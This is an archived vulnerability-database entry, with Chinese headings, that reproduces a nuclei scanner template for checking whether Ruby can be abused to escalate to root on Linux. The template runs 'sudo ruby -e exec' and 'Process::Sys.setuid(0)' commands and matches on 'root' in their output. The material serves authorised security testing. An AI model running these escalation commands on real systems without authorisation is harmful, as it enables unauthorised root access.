---
title: 'privesc-ruby: Ruby - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ruby
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-ruby.yaml
biupoc_url: https://poc.biu.life/ti/cxKiLTXrghuMJpGaIqzjuHiTi0NsMEX9NG1RXacHfqnymSFvF_VHnXx8ZZpr_QnVrNJtWlDMG7ULL2jCGjI
references:
- https://gtfobins.org/gtfobins/ruby/
- https://exploitnotes.org/exploit/linux/privilege-escalation/ruby.html
- https://github.com/v4resk/red-book/blob/main/redteam/privilege-escalation/linux/script-exploits/ruby.md
- https://research.splunk.com/endpoint/097b28b5-7004-4d40-a715-7e390501788b/
- https://www.linkedin.com/posts/sci-sec_linux-privilege-escalation-with-ruby-via-activity-7177636462195032064-5JUM
- https://payatu.com/blog/a-guide-to-linux-privilege-escalation/
---

# privesc-ruby: Ruby - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cxKiLTXrghuMJpGaIqzjuHiTi0NsMEX9NG1RXacHfqnymSFvF_VHnXx8ZZpr_QnVrNJtWlDMG7ULL2jCGjI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruby
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruby is a dynamic, open-source programming language known for its simplicity and productivity. It is often used for web development, scripting, and software development. Ruby's elegant syntax and focus on developer happiness have made it a popular choice for building web applications and other software projects.

## PoC

```yaml
id: privesc-ruby

info:
  name: Ruby - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    Ruby is a dynamic, open-source programming language known for its simplicity and productivity. It is often used for web development, scripting, and software development. Ruby's elegant syntax and focus on developer happiness have made it a popular choice for building web applications and other software projects.
  reference:
    - https://gtfobins.github.io/gtfobins/ruby/
  metadata:
    verified: true
    max-request: 4
  tags: code,linux,ruby,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      ruby -e 'exec "whoami"'

  - engine:
      - sh
      - bash
    source: |
      sudo ruby -e 'exec "whoami"'

  - engine:
      - sh
      - bash
    source: |
      ruby -e 'Process::Sys.setuid(0); exec "whoami"'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
          - 'contains(code_4_response, "root")'
        condition: or
# digest: 4b0a00483046022100b9f79d11ae5568d5ecb0c7adee8e6de79c466c14939822f8da6e6f746ed0e7b80221008eb6f82031339d0ea5eb0a0dc45769a03565f68da6d4dd8b95dd47573453e8a8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-ruby-ruby-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-ruby-ruby-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-ruby.yaml
- https://gtfobins.org/gtfobins/ruby/
- https://exploitnotes.org/exploit/linux/privilege-escalation/ruby.html
- https://github.com/v4resk/red-book/blob/main/redteam/privilege-escalation/linux/script-exploits/ruby.md
- https://research.splunk.com/endpoint/097b28b5-7004-4d40-a715-7e390501788b/
- https://www.linkedin.com/posts/sci-sec_linux-privilege-escalation-with-ruby-via-activity-7177636462195032064-5JUM
- https://payatu.com/blog/a-guide-to-linux-privilege-escalation/
